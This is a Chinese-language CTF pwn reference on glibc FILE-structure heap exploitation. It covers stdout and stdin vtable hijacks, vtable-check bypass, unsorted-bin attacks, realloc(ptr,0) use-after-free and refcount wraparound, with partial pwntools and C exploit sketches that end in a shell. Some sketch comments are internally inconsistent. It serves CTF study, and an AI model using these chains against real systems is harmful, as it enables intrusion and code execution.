# CTF Pwn - 堆 FILE 结构体攻击

针对 libc 2.23-2.27+ 的 FILE 结构体（_IO_FILE）利用：fastbin→stdout vtable 劫持、_IO_buf_base 空字节覆盖、glibc 2.24+ vtable 校验绕过、针对 FILE 字段的 unsorted-bin 攻击，以及通过上述 FILE 原语落地的菜单驱动 UAF / 引用计数缺陷。对于经典的堆攻击（House of *、unlink、tcache、musl），见 [heap-techniques.md](heap-techniques.md)。

## 目录
- [针对 PIE + Full RELRO 的 Fastbin stdout Vtable 两阶段劫持（ASIS CTF 2017）](#fastbin-stdout-vtable-two-stage-hijack-for-pie--full-relro-asis-ctf-2017)
- [_IO_buf_base 空字节覆盖劫持 stdin（Tokyo Westerns 2017）](#_io_buf_base-null-byte-overwrite-for-stdin-hijack-tokyo-westerns-2017)
- [glibc 2.24+ _IO_FILE Vtable 校验绕过（HITCON 2017）](#glibc-224-_io_file-vtable-validation-bypass-hitcon-2017)
- [针对 stdin _IO_buf_end 的 Unsorted Bin 攻击（HITCON 2017）](#unsorted-bin-attack-on-stdin-_io_buf_end-hitcon-2017)
- [通过 mp_ 结构体破坏 Unsorted Bin（HITCON 2017）](#unsorted-bin-corruption-via-mp_-structure-hitcon-2017)
- [将 realloc(ptr, 0) 当作 free() 制造 UAF（AceBear 2018）](#reallocptr-0-as-free-for-uaf-acebear-2018)
- [单字节引用计数回绕导致 UAF（WhiteHat Grand Prix 2018）](#single-byte-reference-counter-wraparound-to-uaf-whitehat-grand-prix-2018)

---

## 针对 PIE + Full RELRO 的 Fastbin stdout Vtable 两阶段劫持（ASIS CTF 2017）

**模式：** 当 PIE 和 Full RELRO 阻止了 GOT 覆盖时，通过 fastbin 攻击以 libc 的 stdout FILE 结构体为目标，采用两阶段的 vtable 劫持。

```python
from pwn import *

# Stage 1: Fastbin double-free targeting fake chunk inside stdout
# Use 0x7f byte in libc stdout region as fake chunk size (matches 0x70 fastbin)
fake_chunk_addr = libc.sym['_IO_2_1_stdout_'] + 0x91  # contains 0x7f byte

# Double-free in 0x70 fastbin
alloc_a = malloc(0x60)
alloc_b = malloc(0x60)
free(alloc_a)
free(alloc_b)
free(alloc_a)  # double-free: fastbin 0x70 = [a -> b -> a]

# Redirect fastbin to stdout region
malloc(0x60, p64(fake_chunk_addr))  # a's fd -> fake chunk in stdout
malloc(0x60)                         # returns b
malloc(0x60)                         # returns a again

# Stage 2a: First vtable overwrite → gets()
# rdi points to stdout struct, so gets(stdout) reads input into stdout
fake_stdout_chunk = malloc(0x60)     # returns fake chunk overlapping stdout
write_to(fake_stdout_chunk, p64(gets_addr))  # vtable → gets

# Stage 2b: gets() overwrites stdout vtable again → system()
# Next puts() call triggers: vtable lookup → gets(stdout)
# gets() reads from stdin into the stdout struct, overwriting vtable again
# Input: "1\x80;/bin/sh;" — new vtable points to system()
# After gets() returns, next output call triggers system()
```

**关键洞察：** libc 的 stdout 区域中天然存在的 0x7f 字节满足了 0x70 bin 的 fastbin 大小校验。两阶段劫持：首先将 vtable 重定向到 `gets()`（因为 rdi=stdout FILE*），随后 `gets()` 读取第二个指向 `system()` 的 vtable 以及命令字符串。该技术即使在 PIE + Full RELRO 下也有效，因为它针对的是 libc 的可写数据段，而不是 GOT。

**识别时机：** 题目具有 PIE + Full RELRO，并存在堆 UAF 或 double-free。libc 的 FILE 结构体中的 0x7f 字节是通用的 fastbin 目标。检查 `_IO_2_1_stdout_` 区域，寻找位于合适对齐偏移处、可用作伪造 chunk 大小的 0x7f 字节。

**参考：** ASIS CTF 2017

---

## _IO_buf_base 空字节覆盖劫持 stdin（Tokyo Westerns 2017）

**模式：** 空字节（差一）堆溢出破坏了 stdin 中 `_IO_buf_base` 的最低有效字节（该字段位于 `_IO_FILE` 结构内）。这会将 stdin 输入缓冲区指针重定向到 `_short_buf`——一个位于 FILE 结构体自身内部的小型内部缓冲区。随后的 `scanf`/`fgets` 调用便会将攻击者输入直接写入 FILE 结构体，从而能够将 `_IO_buf_base`/`_IO_buf_end` 覆盖为任意地址，实现完整的写原语。

**工作原理：**
```c
// Null byte overwrite targets _IO_buf_base's LSB
// Before: _IO_buf_base = 0x7f...XX00  (points to heap input buffer)
// After:  _IO_buf_base = 0x7f...0000  (points into FILE struct itself,
//                                       landing near _short_buf)
// Next scanf() / fgets() reads input into the FILE struct
// Overwrite _IO_buf_base/_IO_buf_end fields with arbitrary addresses
// Now stdin reads from attacker-controlled memory address
```

**利用链：**
```python
# 1. Arrange heap: allocation immediately before stdin's _IO_buf_base
#    (requires heap grooming so chunk is adjacent to FILE struct)

# 2. Null-byte overflow: write one 0x00 byte past chunk boundary
#    → corrupts _IO_buf_base LSB → points into FILE struct

# 3. Next read (scanf/fgets): input written into FILE struct fields
#    → overwrite _IO_buf_base = target_addr, _IO_buf_end = target_addr + size

# 4. Next read: stdin reads from target_addr → arbitrary write primitive
#    → overwrite __free_hook with system() or one_gadget

# 5. Trigger: call a function that invokes free() with a controlled pointer
#    → system("/bin/sh")
```

**关键洞察：** 对 stdin 的 `_IO_buf_base` 进行空字节溢出会将输入缓冲区迁移到 FILE 结构体自身内部，通过标准 I/O 函数提供任意写能力。当最低有效字节被置零时，FILE 结构体内的 `_short_buf` 字段就是天然的落点目标。

**参考：** Tokyo Westerns CTF 2017

---

## glibc 2.24+ _IO_FILE Vtable 校验绕过（HITCON 2017）

**模式：** glibc 2.24+ 会依据 `_IO_vtables` 段校验 vtable 指针，拒绝落在该范围之外的指针。绕过方法：利用可通过两跳解引用到达的未受检子函数条目。通过 unsorted bin 的 fd/bk 安排两个相距 0x10 字节的堆指针。第一个指针设为 `valid_vtable_addr - 0x18`；第二个设为 `system()`。`_IO_flush_all_lockp` 会解引用 `*(addr + 0xd8) + 0x18`，落入一个未受检的子函数，该子函数随后调用 `*(addr + 0xe8)`。

**两跳绕过的工作原理：**
```c
// _IO_flush_all_lockp calls:
//   fp->vtable->_IO_overflow(fp)
// With a valid vtable addr but offset trick:
//   vtable[offset] → points to sub-function outside vtable validation
//   sub-function dereferences further → calls system()

// Heap layout using unsorted bin fd/bk (0x10 apart):
//   [heap + 0x00]: valid_vtable_addr - 0x18   (passes vtable check at offset 0xd8)
//   [heap + 0x10]: system()                   (called via *(addr + 0xe8) dereference)
```

**设置：**
```python
# Place two pointers 0x10 apart using unsorted bin fd/bk as write targets
# unsorted bin attack: write main_arena+88 to target, leak heap/libc
# Craft FILE struct with _flags = " sh\x00" for system() argument
# Trigger exit() → _IO_flush_all_lockp → two-hop call → system("sh")
```

**关键洞察：** vtable 校验只检查地址范围，而不检查通过子函数可达的间接条目——两跳调用链绕过了 `__IO_vtable_check`。处于 unsorted bin 中的 chunk 的 fd/bk 指针恰好相距 0x10 字节，因此它们天然就是所需两个相邻指针槽的目标。

**参考：** HITCON CTF 2017

---

## 针对 stdin _IO_buf_end 的 Unsorted Bin 攻击（HITCON 2017）

**模式：** 差一 NULL 字节制造相互重叠的堆 chunk。释放到 unsorted bin，然后利用 unsorted bin 攻击（破坏 unsorted bin chunk 的 `bk`）将 stdin FILE 结构体的 `_IO_buf_end` 覆盖为一个较大的 libc 地址（main_arena+88）。接下来 `scanf` 调用就会将攻击者数据读入 libc 的 stdin 缓冲区区域——从而能够用 one_gadget 覆盖 `__malloc_hook`。

**利用链：**
```python
# 1. Off-by-one NULL: corrupt next chunk's PREV_INUSE, set prev_size
#    → create overlapping chunks via heap consolidation

# 2. Free victim into unsorted bin
#    → victim->fd = main_arena+88, victim->bk = main_arena+96

# 3. Unsorted bin attack: set victim->bk = &stdin._IO_buf_end - 0x10
#    When malloc() removes victim from unsorted bin:
#    → victim->bk->fd = victim   (writes heap address → _IO_buf_end)
#    But for full attack: set bk = &target - 0x10 to write main_arena+88 there

# 4. stdin._IO_buf_end is now a large value → next scanf reads huge input
#    → attacker data written into libc stdin buffer region
#    → __malloc_hook in that region gets overwritten with one_gadget

# 5. Trigger: any malloc() call → __malloc_hook → one_gadget → shell
```

**关键洞察：** 对 `_IO_buf_end` 的 unsorted bin 攻击会使 `scanf` 从 libc 数据段内一块由攻击者控制的缓冲区区域读取。由于 `__malloc_hook` 位于 libc 中 stdin 缓冲区附近，单次大读取即可用 one_gadget 地址将其覆盖。

**参考：** HITCON CTF 2017

---

## 通过 mp_ 结构体破坏 Unsorted Bin（HITCON 2017）

**模式：** glibc 的 `mp_`（`malloc_par`）全局结构体位于 libc 数据段中 unsorted bin 附近。堆溢出结合 unsorted bin 破坏可将 `mp_->bk` 覆盖为 `mp_` 内部的地址。`mp_` 结构体包含的某些字段在被解释为 free chunk 头部时，能够通过 unsorted bin 校验（`size < system_mem`）。从该“chunk”分配可授予 `mp_` 内部的写访问，从而可以覆盖 `__malloc_hook`。需要对堆地址对齐进行部分 ASLR 暴力猜测（1/16 概率）。

**为什么 mp_ 可行：**
```c
// mp_ layout (glibc 2.23, near unsorted bin in libc BSS):
// struct malloc_par {
//   unsigned long  trim_threshold;   // offset 0x00 — large value, passes size check
//   unsigned long  top_pad;          // offset 0x08
//   ...
//   unsigned long  system_mem;       // offset 0x48 — must be > fake chunk size
// };
// mp_.trim_threshold interpreted as chunk size → satisfies unsorted bin checks
// malloc from mp_-as-chunk returns memory overlapping mp_ fields
// Write __malloc_hook offset within mp_ → control next malloc → one_gadget
```

**利用：**
```python
# Heap overflow: corrupt unsorted bin chunk's bk to point into mp_
corrupted_bk = mp_addr + FAKE_CHUNK_OFFSET  # offset where size field looks valid

# Trigger unsorted bin traversal: malloc() of appropriate size
# → unsorted bin unlinks fake chunk at mp_
# → returns pointer into mp_ data
# Write one_gadget to __malloc_hook offset within returned chunk
malloc(size)  # returns mp_+0x10
write_to_result(one_gadget)  # overwrites __malloc_hook

# Trigger: next malloc() → __malloc_hook → one_gadget → shell
```

**关键洞察：** glibc 的 `mp_` 全局结构体天然就能通过 unsorted bin 校验——其 `trim_threshold` 字段可作为极具说服力的伪造 chunk 大小。通过 unsorted bin 破坏在那里植入伪造的 free chunk，即可直接分配到 glibc 元数据内部，无需在堆侧进行任何伪造 chunk 构造。

**参考：** HITCON CTF 2017

---

## 将 realloc(ptr, 0) 当作 free() 制造 UAF（AceBear 2018）

**模式：** 在许多 glibc 版本中，`realloc(ptr, 0)` 的行为类似于 `free(ptr)`，会将 chunk 归还到 freelist，而应用程序可能仍保留旧指针——从而造成 use-after-free。

**工作原理：**
```c
// C standard says realloc(ptr, 0) is implementation-defined
// In glibc: realloc(ptr, 0) calls free(ptr) and returns NULL
// If the application doesn't check the return value:
void *ptr = malloc(0x80);
ptr = realloc(ptr, 0);    // ptr is now NULL, chunk is freed
// But if the app stores the old pointer separately:
void *saved = ptr;
ptr = realloc(ptr, 0);    // freed, but saved still points to freed chunk
// saved is now a dangling pointer → UAF
```

**利用：**
```python
from pwn import *

# Step 1: Allocate a chunk
add(0, 0x80, b"AAAA")  # chunk at index 0

# Step 2: Trigger realloc with size 0
# Internally calls realloc(ptr, 0) which frees the chunk
edit(0, size=0)  # realloc(ptr, 0) = free(ptr)
# ptr is now freed but the application still holds the pointer at index 0

# Step 3: Allocate new chunk that reuses the freed memory
add(1, 0x80, b"BBBB")  # gets the same address as freed chunk

# Step 4: Read through original index 0 → reads attacker-controlled data from index 1
# Or: write through index 0 to corrupt index 1's chunk
view(0)  # UAF read — sees "BBBB" written by index 1
```

**Tcache 变体（glibc 2.26+）：**
```python
# realloc(ptr, 0) puts the chunk in the tcache bin
# Subsequent malloc of the same size returns the same chunk
# Double reference enables tcache poisoning:

add(0, 0x80, b"AAAA")
edit(0, size=0)           # free via realloc → tcache[0x90]
add(1, 0x80, p64(target)) # reuse freed chunk, write fake fd pointer
# If index 0 still references the chunk:
edit(0, size=0)           # double-free via realloc → tcache poisoning
add(2, 0x80, b"CCCC")    # returns freed chunk
add(3, 0x80, payload)    # returns target address → arbitrary write
```

**关键洞察：** `realloc(ptr, 0)` 的行为由实现定义。在 glibc 中，它会释放该块并返回 NULL。如果应用程序不检查返回值或仍使用旧指针，就会产生 UAF。寻找大小参数由用户控制的 `realloc` 调用——将其设为 0 即可触发释放行为，而无需经过应用程序正常的删除/free 路径，从而可能绕过删除处理程序中的引用计数或指针置空逻辑。

**识别时机：** 题目使用 `realloc` 进行大小调整操作，且大小由用户控制。“编辑”或“调整大小”功能内部调用 `realloc`——检查 size=0 是被特殊处理还是直接透传。此外检查 `realloc` 的返回值是否用于更新已存储的指针（如果没有，旧指针就会变成悬垂指针）。

**参考：** AceBear 2018

---

## 单字节引用计数回绕导致 UAF（WhiteHat Grand Prix 2018）

**模式：** 结构体将自身的引用计数存储在 `uint8_t` 字段中。仅当 `refcount == 0` 时对象才被释放，但由于计数器在 256 处回绕，调用 `addref()` 路径 256 次会使 `refcount` 回到零，而所有仍持有的句柄依然指向一个活动指针。下一次调用 `release()` 会释放该对象——其余句柄全部变成悬垂指针。

**利用草图：**
```c
struct Book {
    uint8_t refcount;     // 1 byte — vulnerable
    char title[32];
    void (*read)(struct Book*);
};

// 1. create(h0)                    refcount = 1
// 2. dup(h0) → h1 ... h256         refcount wraps 1 → 2 → ... → 0
// 3. release(h1)                   refcount = 255 (underflow) → object freed
// 4. Heap reallocation fills the same chunk with attacker data
// 5. read(h0)                      calls attacker-controlled vtable pointer
```

**关键洞察：** 任何用于保护生命周期的计数器都必须足够宽，以超过程序在单次会话中能够创建的句柄数。`uint8_t` 引用计数永远是一个危险信号——需要验证 `addref` 路径是会饱和（保持在 255）还是使用了更宽的类型。该利用只需要 256 次 `addref` 调用和一次额外的 `release`，因此即使是严格限速的句柄 API 也仍然可达。

**参考：** WhiteHat Grand Prix 2018 — writeup 10809
